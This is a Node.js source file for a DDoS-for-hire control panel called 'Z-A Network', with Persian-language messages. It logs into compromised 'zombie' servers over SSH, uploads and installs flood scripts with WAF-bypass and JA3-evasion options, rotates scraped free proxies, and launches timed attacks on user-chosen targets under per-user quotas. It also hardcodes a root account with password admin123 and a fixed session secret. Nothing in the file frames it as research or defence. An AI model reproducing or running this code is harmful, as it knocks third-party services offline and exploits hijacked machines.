'use strict';

const express = require('express');
const session = require('express-session');
const bodyParser = require('body-parser');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { Client } = require('ssh2');
const axios = require('axios');

const CONFIG = {
  PORT: process.env.PORT || 6969,
  SECRET_KEY: 'ZA-NETWORK-SECRET-6767',
  REMOTE_DIR: '/root/attack',
  SSH_TIMEOUT: 15000,
  PROXY_FILE: 'proxy.txt',
  BANNER_FILE: 'banner.txt',
  PROXY_API: 'https://cdn.jsdelivr.net/gh/proxyscrape/free-proxy-list@main/proxies/all/data.json',
};

const DATA_DIR = path.join(__dirname, 'data');
if (!fs.existsSync(DATA_DIR)) fs.mkdirSync(DATA_DIR);

const hashPass = (pass) => crypto.createHash('sha256').update(pass).digest('hex');

function loadDB(file, fallback) {
  const fp = path.join(DATA_DIR, file);
  if (fs.existsSync(fp)) { try { return JSON.parse(fs.readFileSync(fp, 'utf8')); } catch { } }
  fs.writeFileSync(fp, JSON.stringify(fallback, null, 2));
  return fallback;
}
function saveDB(file, data) {
  fs.writeFileSync(path.join(DATA_DIR, file), JSON.stringify(data, null, 2));
}

// ── DATABASE & LOGIN FIX ──────────────────────────────────────────────────
let dbUsers = loadDB('users.json', {});
if (!dbUsers['root'] || dbUsers['root'].role !== 'owner') {
  dbUsers['root'] = { username: 'root', password: hashPass('admin123'), role: 'owner', maxDuration: 0, maxZombies: 0, created: '2026-12-11' };
  saveDB('users.json', dbUsers);
  console.log('[DB] Root user created/reset to admin123');
}

const db = {
  users: dbUsers,
  servers: loadDB('servers.json', []),
  sessions: {},
  history: loadDB('history.json', []),
  proxies: loadDB('proxies.json', { list: [], lastUpdated: 0 }),
};

const METHODS = [
  { id: 'arvancloud', name: 'ArvanCloud', file: 'ArvanCloud.js', deps: ['hpack'], needsBanner: true, build: (t, d, p, th, r) => `node ArvanCloud.js ${t} ${d} ${p} ${th} ${r} -bypass -redirect -c` },
  { id: 'crush', name: 'C-Rush', file: 'c-rush.js', deps: ['colors', 'node-bash-title', 'hpack', 'axios'], needsBanner: false, build: (t, d, p, th, r) => `node c-rush.js ${t} ${d} ${p} ${th} ${r} -c -h -v 2 -j 0.3` },
  { id: 'pvhttp', name: 'PV-HTTP', file: 'pv-http.js', deps: ['yargs', 'chalk@4', 'undici'], needsBanner: false, build: (t, d, p, th, r) => `node pv-http.js --url ${t} --time ${Math.max(1, Math.ceil(d/60))} --conc ${th} --attack none --adv-burst --adaptive-delay --ja3-evasion` }
];
const getMethod = id => METHODS.find(m => m.id === id);

// ── SSH UTILS ────────────────────────────────────────────────────────────
function sshConnect(server) {
  return new Promise((resolve, reject) => {
    const conn = new Client();
    const timer = setTimeout(() => reject(new Error('SSH Timeout')), CONFIG.SSH_TIMEOUT);
    conn.on('ready', () => { clearTimeout(timer); resolve(conn); });
    conn.on('error', (e) => { clearTimeout(timer); reject(e); });
    conn.connect({ host: server.host, port: server.port || 22, username: server.username, password: server.password, readyTimeout: CONFIG.SSH_TIMEOUT });
  });
}
function sshExec(conn, cmd) {
  return new Promise((resolve) => {
    conn.exec(cmd, (err, stream) => {
      if (err) return resolve({ out: '', err: err.message });
      let out = '', errOut = '';
      stream.on('data', d => out += d.toString());
      stream.stderr.on('data', d => errOut += d.toString());
      stream.on('close', () => resolve({ out, err: errOut }));
    });
  });
}
function sshUpload(conn, local, remote) {
  return new Promise((resolve, reject) => {
    conn.sftp((err, sftp) => {
      if (err) return reject(err);
      sftp.fastPut(local, remote, e => { try { sftp.end(); } catch {} e ? reject(e) : resolve(); });
    });
  });
}
function sshPutString(conn, content, remote) {
  const tmp = path.join(DATA_DIR, `.tmp_${Date.now()}`);
  fs.writeFileSync(tmp, content);
  return sshUpload(conn, tmp, remote).finally(() => { try { fs.unlinkSync(tmp); } catch {} });
}

async function ensureRemoteSetup(conn, methodId) {
  const method = getMethod(methodId);
  await sshExec(conn, `mkdir -p ${CONFIG.REMOTE_DIR}`);
  const localMethod = path.join(__dirname, method.file);
  if (fs.existsSync(localMethod)) {
    const localHash = crypto.createHash('sha1').update(fs.readFileSync(localMethod)).digest('hex');
    const remoteHash = (await sshExec(conn, `sha1sum ${CONFIG.REMOTE_DIR}/${method.file} 2>/dev/null | awk '{print $1}'`)).out.trim();
    if (localHash !== remoteHash) await sshUpload(conn, localMethod, `${CONFIG.REMOTE_DIR}/${method.file}`);
  } else throw new Error(`Method file ${method.file} missing locally`);

  const localProxy = path.join(__dirname, CONFIG.PROXY_FILE);
  if (fs.existsSync(localProxy)) {
    const localHash = crypto.createHash('sha1').update(fs.readFileSync(localProxy)).digest('hex');
    const remoteHash = (await sshExec(conn, `sha1sum ${CONFIG.REMOTE_DIR}/${CONFIG.PROXY_FILE} 2>/dev/null | awk '{print $1}'`)).out.trim();
    if (localHash !== remoteHash) await sshUpload(conn, localProxy, `${CONFIG.REMOTE_DIR}/${CONFIG.PROXY_FILE}`);
  }

  if (method.needsBanner) await sshPutString(conn, '\n  Z-A NETWORK BANNER\n\n', `${CONFIG.REMOTE_DIR}/${CONFIG.BANNER_FILE}`);

  const deps = method.deps.join(' ');
  const installRes = await sshExec(conn, `cd ${CONFIG.REMOTE_DIR} && { [ -f package.json ] || echo '{"name":"za-remote","private":true}' > package.json; npm install ${deps} --no-audit --no-fund --silent 2>&1 | tail -5; }`);
  if (installRes.err && !installRes.err.includes('npm WARN')) throw new Error('npm install failed: ' + installRes.err.slice(0, 200));
  return true;
}

function getFreeZombies() {
  const busy = new Set(Object.values(db.sessions).filter(s => s.status === 'running').map(s => s.serverId));
  return db.servers.filter(s => s.status !== 'offline' && !busy.has(s.id));
}
function getBusyCount() {
  const busy = new Set(Object.values(db.sessions).filter(s => s.status === 'running').map(s => s.serverId));
  return db.servers.filter(s => busy.has(s.id)).length;
}

async function launchOnZombie(server, methodId, target, duration, threads, rate) {
  const method = getMethod(methodId);
  const conn = await sshConnect(server);
  try {
    await ensureRemoteSetup(conn, methodId);
    const cmd = method.build(target, duration, CONFIG.PROXY_FILE, threads, rate);
    const res = await sshExec(conn, `cd ${CONFIG.REMOTE_DIR} && setsid ${cmd} < /dev/null > /tmp/za_${server.id}_${Date.now()}.log 2>&1 & echo $!`);
    const pid = res.out.trim().split('\n').pop();
    if (!pid || isNaN(pid)) throw new Error(`PID failed: ${res.err.slice(0, 50)}`);
    return { pid, serverId: server.id };
  } finally { conn.end(); }
}

async function fetchLiveProxies() {
  try {
    const res = await axios.get(CONFIG.PROXY_API, { timeout: 20000 });
    const unique = [...new Set(res.data.map(p => `${p.ip}:${p.port}`))];
    db.proxies.list = unique; db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies);
    fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), unique.join('\n'));
    return { success: true, count: unique.length };
  } catch (e) { return { success: false, error: e.message }; }
}

// ── EXPRESS APP ──────────────────────────────────────────────────────────
const app = express();
app.use(bodyParser.json());
app.use(express.static(__dirname)); // Serve files from root directly
app.use(session({ secret: CONFIG.SECRET_KEY, resave: false, saveUninitialized: true, cookie: { maxAge: 24*60*60*1000 } }));

const auth = (req, res, next) => req.session.user ? next() : res.status(401).json({ error: 'Unauthorized' });
const admin = (req, res, next) => {
  if (!req.session.user) return res.status(401).json({ error: 'Unauthorized' });
  if (req.session.user.role === 'owner' || req.session.user.role === 'admin') return next();
  res.status(403).json({ error: 'Admin access required' });
};

app.post('/api/login', (req, res) => {
  const { username, password } = req.body;
  const user = db.users[username];
  if (user && user.password === hashPass(password)) {
    req.session.user = { username: user.username, role: user.role, maxDuration: user.maxDuration, maxZombies: user.maxZombies || 0 };
    return res.json({ success: true, user: req.session.user });
  }
  res.status(401).json({ error: 'نام کاربری یا رمز عبور اشتباه است' });
});
app.get('/api/logout', (req, res) => { req.session.destroy(); res.json({ success: true }); });
app.get('/api/me', auth, (req, res) => res.json(req.session.user));

app.get('/api/stats', auth, (req, res) => {
  const online = db.servers.filter(s => s.status !== 'offline').length;
  const busy = getBusyCount();
  res.json({
    totalZombies: db.servers.length, onlineZombies: online, busyZombies: busy, freeZombies: online - busy,
    activeAttacks: Object.values(db.sessions).filter(s => s.status === 'running').length,
    totalProxies: db.proxies.list.length, lastProxyUpdate: db.proxies.lastUpdated,
    userLimits: req.session.user, history: db.history.slice(-10).reverse()
  });
});

app.post('/api/attack', auth, async (req, res) => {
  const { target, duration, method, threads, rate, zombieCount } = req.body;
  const user = req.session.user;
  if (!target || !duration || !getMethod(method)) return res.status(400).json({ error: 'Invalid input' });
  const count = Math.max(1, parseInt(zombieCount) || 1);
  if (user.maxZombies > 0 && count > user.maxZombies) return res.status(403).json({ error: `حداکثر زامبی مجاز شما ${user.maxZombies} است` });
  if (user.maxDuration > 0 && duration > user.maxDuration) return res.status(403).json({ error: `حداکثر زمان شما ${user.maxDuration} ثانیه است` });

  const free = getFreeZombies();
  if (free.length < count) return res.status(400).json({ error: `زامبی آزاد کافی نیست. موجودی: ${free.length}` });

  const selected = [...free].sort(() => Math.random() - 0.5).slice(0, count);
  const results = { success: [], failed: [] };
  const t = parseInt(threads) || 16, r = parseInt(rate) || 90;

  for (const server of selected) {
    try {
      const result = await launchOnZombie(server, method, target, parseInt(duration), t, r);
      const sessionId = `sess_${Date.now()}_${server.id.slice(-4)}`;
      db.sessions[sessionId] = { id: sessionId, target, method, duration: parseInt(duration), serverId: server.id, pid: result.pid, status: 'running', owner: user.username };
      results.success.push(server.name || server.host);
    } catch (e) { results.failed.push(`${server.name}: ${e.message}`); }
  }
  if (results.success.length > 0) {
    db.history.push({ method, target, duration: parseInt(duration), zombies: results.success.length, time: new Date().toISOString(), user: user.username });
    saveDB('history.json', db.history);
  }
  res.json({ success: results.success.length > 0, message: `حمله روی ${results.success.length} زامبی اجرا شد`, details: results });
});

app.get('/api/servers', auth, (req, res) => {
  const busy = new Set(Object.values(db.sessions).filter(s => s.status === 'running').map(s => s.serverId));
  res.json(db.servers.map(s => ({ id: s.id, name: s.name, host: s.host, port: s.port, status: s.status, busy: busy.has(s.id) })));
});
app.post('/api/servers', admin, (req, res) => {
  const s = { id: 'srv_' + Date.now(), name: req.body.name || req.body.host, host: req.body.host, port: req.body.port || 22, username: req.body.username, password: req.body.password, status: 'online' };
  db.servers.push(s); saveDB('servers.json', db.servers); res.json({ success: true });
});
app.delete('/api/servers/:id', admin, (req, res) => { db.servers = db.servers.filter(s => s.id !== req.params.id); saveDB('servers.json', db.servers); res.json({ success: true }); });

app.get('/api/users', admin, (req, res) => res.json(Object.values(db.users).map(u => ({ username: u.username, role: u.role, maxDuration: u.maxDuration, maxZombies: u.maxZombies, created: u.created }))));
app.post('/api/users', admin, (req, res) => {
  if (db.users[req.body.username]) return res.status(400).json({ error: 'نام کاربری تکراری است' });
  db.users[req.body.username] = { username: req.body.username, password: hashPass(req.body.password), role: req.body.role || 'user', maxDuration: Number(req.body.maxDuration) || 60, maxZombies: Number(req.body.maxZombies) || 1, created: new Date().toISOString().split('T')[0] };
  saveDB('users.json', db.users); res.json({ success: true });
});
app.delete('/api/users/:username', admin, (req, res) => {
  if (req.params.username === 'root') return res.status(400).json({ error: 'نمی‌توانید root را حذف کنید' });
  delete db.users[req.params.username]; saveDB('users.json', db.users); res.json({ success: true });
});

app.get('/api/proxies', auth, (req, res) => res.json({ list: db.proxies.list, count: db.proxies.list.length, lastUpdated: db.proxies.lastUpdated }));
app.post('/api/proxies/scrape', admin, async (req, res) => res.json(await fetchLiveProxies()));
app.post('/api/proxies/add', admin, (req, res) => {
  if (!req.body.proxy.includes(':')) return res.status(400).json({ error: 'فرمت اشتباه است (IP:PORT)' });
  if (!db.proxies.list.includes(req.body.proxy)) {
    db.proxies.list.push(req.body.proxy); db.proxies.lastUpdated = Date.now();
    saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  }
  res.json({ success: true });
});
app.delete('/api/proxies/:proxy', admin, (req, res) => {
  db.proxies.list = db.proxies.list.filter(p => p !== decodeURIComponent(req.params.proxy));
  saveDB('proxies.json', db.proxies); fs.writeFileSync(path.join(__dirname, CONFIG.PROXY_FILE), db.proxies.list.join('\n'));
  res.json({ success: true });
});

// Fallback to index.html
app.use((req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.listen(CONFIG.PORT, '0.0.0.0', () => {
  console.log(`[Z-A Network] Server running on port ${CONFIG.PORT}`);
  console.log(`[Z-A Network] Admin: root | Pass: admin123`);
});